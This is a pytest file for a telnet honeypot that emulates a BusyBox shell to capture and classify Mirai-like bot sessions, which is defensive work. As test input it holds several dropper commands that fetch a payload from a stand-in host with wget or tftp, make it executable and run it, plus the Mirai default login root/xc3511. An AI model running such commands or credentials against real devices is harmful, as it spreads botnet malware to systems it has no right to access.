import asyncio

import pytest
from test_listener import drain, free_port

from flensburg.config import ShellConfig, load_config
from flensburg.pipeline import Pipeline
from flensburg.shell import ELF_HEADER, Session, Shells, strip_telnet, unescape_echo


def test_unescape_and_strip():
    assert unescape_echo(r"\147\141\171\x41\n") == b"gayA\n"
    assert unescape_echo(r"\0101") == b"A"
    assert strip_telnet(bytes([255, 251, 1]) + b"ro" + bytes([255, 255]) + b"ot") == \
        b"ro\xffot"
    assert strip_telnet(bytes([255, 250, 24, 0, 1, 255, 240]) + b"x") == b"x"


def test_session_answers_like_busybox():
    s = Session(ShellConfig())
    assert s.run_line("/bin/busybox ECCHI") == b"ECCHI: applet not found\r\n"
    assert s.run_line("enable") == b"-sh: enable: not found\r\n"
    assert s.run_line("system; shell; sh").startswith(
        b"-sh: system: not found\r\n-sh: shell: not found\r\n\r\n\r\nBusyBox")
    assert s.run_line("/bin/busybox echo -e '\\147\\141\\171'") == b"gay\r\n"
    assert s.run_line("cat /bin/echo") == ELF_HEADER
    assert b"ARMv7" in s.run_line("cat /proc/cpuinfo")
    # Called bare (a loader checking the applet exists), wget and tftp print their usage, not
    # an empty line that makes some bots give up.
    assert b"Usage: wget" in s.run_line("wget")
    assert b"Usage: tftp" in s.run_line("tftp")
    assert s.run_line("cd /tmp || cd /var/run; /bin/busybox wget http://198.51.100.9/bins/x.arm7"
                      " -O dvr; chmod 777 dvr; ./dvr telnet.arm; /bin/busybox IHCCE") \
        .endswith(b"IHCCE: applet not found\r\n")
    assert s.downloads == ["http://198.51.100.9/bins/x.arm7"]
    s.run_line("tftp -g -r mips 203.0.113.4; echo -ne '\\x7f\\x45\\x4c\\x46' > .s")
    assert "203.0.113.4" in s.downloads and s.echo_bytes == 4
    assert s.run_line("foo") == b"sh: foo: not found\r\n"
    assert len(s.commands) == 11


def run_shell(cfg, script):
    port = free_port()
    pipeline = Pipeline("t", 1000, [])
    shells = Shells([port], cfg, pipeline, host="127.0.0.1")

    async def main():
        await shells.start()
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            seen = b""
            for wait_for, send in script:
                while wait_for.encode() not in seen:
                    seen += await asyncio.wait_for(reader.read(4096), 2)
                seen = b""
                writer.write(send.encode())
                await writer.drain()
            await asyncio.sleep(0.2)
            writer.close()
            await asyncio.sleep(0.2)
        finally:
            await shells.stop()
    asyncio.run(main())
    return drain(pipeline)


def test_mirai_like_session():
    cfg = ShellConfig(capture_credentials=True, login="listed")
    recs = run_shell(cfg, [
        ("login: ", "root\r\n"), ("Password: ", "wrong\r\n"),
        ("login: ", "root\r\n"), ("Password: ", "xc3511\r\n"),
        ("# ", "enable\r\nsystem\r\n/bin/busybox MIRAI\r\n"),
        ("applet not found", "cd /tmp; wget http://198.51.100.9/m.sh; sh m.sh\r\n"),
        ("# ", "exit\r\n"),
    ])
    assert len(recs) == 1
    d = recs[0]["detail"]
    assert recs[0]["kind"] == "session" and d["logged_in"] and d["protocol"] == "telnet"
    assert d["logins"] == [["root", "wrong"], ["root", "xc3511"]]
    assert d["commands"] == ["enable", "system", "/bin/busybox MIRAI",
                             "cd /tmp; wget http://198.51.100.9/m.sh; sh m.sh"]
    assert d["downloads"] == ["http://198.51.100.9/m.sh"] and d["ended"] == "closed"
    assert "wget" in d["text"] and "xc3511" not in d["text"]


def test_third_try_and_redaction():
    recs = run_shell(ShellConfig(), [
        ("login: ", "a\r\n"), ("Password: ", "b\r\n"), ("login: ", "c\r\n"),
        ("Password: ", "d\r\n"), ("login: ", "e\r\n"), ("Password: ", "f\r\n"),
        ("# ", "uname -a\r\n"), ("# ", "exit\r\n"),
    ])
    d = recs[0]["detail"]
    assert d["logged_in"] and [u for u, _ in d["logins"]] == ["a", "c", "e"]
    assert {p for _, p in d["logins"]} == {"[redacted]"}


def test_config_accepts_shell_rules():
    cfg = load_config("examples/flensburg-vps.yaml")
    assert cfg.shell.login == "third"
    with pytest.raises(Exception, match="style"):
        from flensburg.config import PortRule
        PortRule(ports=[23], handler="shell", style="ssh")


def test_console_reads_sessions(tmp_path):
    import json

    from test_console_v2 import make_web, rec

    from flensburg.console.correlate import Correlator, command_sequence

    hub, _ = make_web(tmp_path)
    corr = Correlator(86400)
    for n, ip in enumerate(("192.0.2.1", "192.0.2.2")):
        r = rec(n + 1, ip=ip, port=23, kind="session")
        r["detail"] = {"handler": "shell", "protocol": "telnet", "logged_in": True,
                       "logins": [["root", "xc3511"]],
                       "commands": ["enable", f"/bin/busybox {'ECCHI' if n else 'IHCCE'}",
                                    f"cd /tmp; wget http://198.51.100.{n}/x.sh; sh x.sh"],
                       "downloads": [f"http://198.51.100.{n}/x.sh"],
                       "data_b64": "", "text": ""}
        hub.publish("vps", r)
        corr.observe(json.loads(hub.buffer[-1]))
    e = json.loads(hub.buffer[-1])
    assert e["cr"] == [["telnet", "root", "xc3511"]]
    assert "activity:shell" in e["tg"] and "tool:busybox-bot" in e["tg"]
    assert e["x"].startswith("shell · 3 cmds")
    rows = corr.list_patterns("commands", 0)
    assert rows[0]["sources"] == 2
    assert rows[0]["label"] == "enable ; /bin/busybox <check> ; cd /tmp ; wget <url> ; sh x.sh" \
        or rows[0]["label"].startswith("enable ; /bin/busybox <check>")
    assert command_sequence([]) is None


def run_shell_bytes(cfg, script):
    """Like run_shell, with raw bytes, and each send split into the given pieces."""
    port = free_port()
    pipeline = Pipeline("t", 1000, [])
    shells = Shells([port], cfg, pipeline, host="127.0.0.1")

    async def main():
        await shells.start()
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            seen = b""
            for wait_for, pieces in script:
                while wait_for not in seen:
                    seen += await asyncio.wait_for(reader.read(4096), 2)
                seen = b""
                for piece in pieces:
                    writer.write(piece)
                    await writer.drain()
                    await asyncio.sleep(0.05)
            await asyncio.sleep(0.2)
            writer.close()
            await asyncio.sleep(0.2)
        finally:
            await shells.stop()
    asyncio.run(main())
    return drain(pipeline)


def test_negotiation_cut_between_reads_stays_out_of_the_user_name():
    from flensburg.shell import split_telnet
    assert split_telnet(b"\xff") == (b"", b"\xff")
    assert split_telnet(b"\xff\xfe") == (b"", b"\xff\xfe")
    assert split_telnet(b"\xff\xfe\x01root") == (b"root", b"")
    recs = run_shell_bytes(ShellConfig(capture_credentials=True, login="listed"), [
        (b"login: ", [b"\xff", b"\xfe\x01root\r\n"]), (b"Password: ", [b"xc3511\r\n"]),
        (b"# ", [b"exit\r\n"]),
    ])
    d = recs[0]["detail"]
    assert d["logins"] == [["root", "xc3511"]] and d["logged_in"]


def test_and_or_and_downloads_like_a_shell():
    s = Session(ShellConfig())
    assert s.run_line("/bin/busybox cat /proc/self/exe || cat /proc/self/exe").count(
        b"\x7fELF") == 1
    out = s.run_line("cd /tmp/; wget http://198.51.100.2/arm7 -O .y 2>/dev/null && ls .y && "
                     "echo __UP1__")
    assert out == b".y\r\n__UP1__\r\n"
    assert s.run_line("cat /nope && echo bad || echo good").endswith(b"good\r\n")
    assert b"PING 1.1.1.1" in s.run_line("ping -c 1 1.1.1.1")
    assert s.run_line("touch /tmp/.t && echo __OK__ && rm -f /tmp/.t") == b"__OK__\r\n"
    assert "/tmp/.t" not in s.files


def test_binary_lines_hang_up():
    rpc = b"\x80\x00\x00(r\xfe\x1d\x13\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01\x86\xa0\r\n"
    recs = run_shell_bytes(ShellConfig(login="listed"), [
        (b"login: ", [b"root\r\n"]), (b"Password: ", [b"xc3511\r\n"]),
        (b"# ", [rpc * 6]),
    ])
    d = recs[0]["detail"]
    assert d["ended"] == "garbage" and len(d["commands"]) < 6


def test_binary_user_name_never_gets_in():
    recs = run_shell_bytes(ShellConfig(login="any"), [
        (b"login: ", [b"\x80\x00\x00(\x01\x02\r\n"]), (b"Password: ", [b"x\r\n"]),
        (b"login: ", [b"x\r\n"]),
    ])
    assert recs[0]["detail"]["logged_in"] is False


def test_full_dropper_command_is_kept():
    from flensburg.shell import MAX_COMMAND_TEXT
    assert MAX_COMMAND_TEXT >= 1000
    s = Session(ShellConfig())
    line = ("wget http://1.2.3.4:56674/i || curl -O http://1.2.3.4:56674/i; "
            "chmod 777 i || (cp /bin/ls ii;cat i >ii); ./i; echo -e ADVMIJBR") + " #" + "x" * 300
    s.run_line(line)
    assert s.commands[-1] == line  # the whole chain, tail included, not cut at 300


def test_telnet_options_fingerprint():
    from flensburg.shell import telnet_options
    assert telnet_options(b"\xff\xfe\x01\xff\xfd\x18root") == ["fe01", "fd18"]
    assert telnet_options(b"root\r\n") == []


def test_truncated_says_whether_something_is_missing():
    def session(line, **cfg):
        script = [("login: ", "root\r\n"), ("Password: ", "xc3511\r\n"), ("# ", line + "\r\n"),
                  ("# ", "exit\r\n")]
        return run_shell(ShellConfig(**cfg), script)[0]["detail"]

    line = "wget http://192.0.2.9/" + "a" * 3000 + "; ./i"
    d = session(line)
    assert d["commands"][0] == line and d["truncated"] is False
    assert session("echo " + "b" * 5000)["truncated"] is True  # longer than a terminal's line
    assert session("echo " + "b" * 2000, max_input_bytes=1024)["truncated"] is True


def test_router_words_and_the_inner_shell():
    s = Session(ShellConfig())
    for word in ("enable", "system", "shell", "linuxshell", "start"):
        assert s.run_line(word) == f"-sh: {word}: not found\r\n".encode()
    assert b"built-in shell (ash)" in s.run_line("sh")
    assert s.run_line("nonsense") == b"sh: nonsense: not found\r\n"
    assert s.run_line("sh ./x.sh") == b""
    assert s.run_line("/bin/busybox ECCHI") == b"ECCHI: applet not found\r\n"


def test_every_command_gets_a_prompt_even_sent_all_at_once():
    recs = run_shell(ShellConfig(), [("login: ", "root\r\n"), ("Password: ", "xc3511\r\n"),
                                     ("# ", "enable\r\nsystem\r\nshell\r\nsh\r\n"
                                            "/bin/busybox ECCHI\r\n"),
                                     ("ECCHI: applet not found", "exit\r\n")])
    d = recs[0]["detail"]
    assert len(d["commands"]) == d["answered"] == 5


def test_why_a_login_got_in():
    listed = run_shell(ShellConfig(), [("login: ", "root\r\n"), ("Password: ", "xc3511\r\n"),
                                       ("# ", "exit\r\n")])
    third = [("login: ", "a\r\n"), ("Password: ", "b\r\n")] * 3 + [("# ", "exit\r\n")]
    assert listed[0]["detail"]["accepted_by"] == "list"
    assert run_shell(ShellConfig(), third)[0]["detail"]["accepted_by"] == "third try"
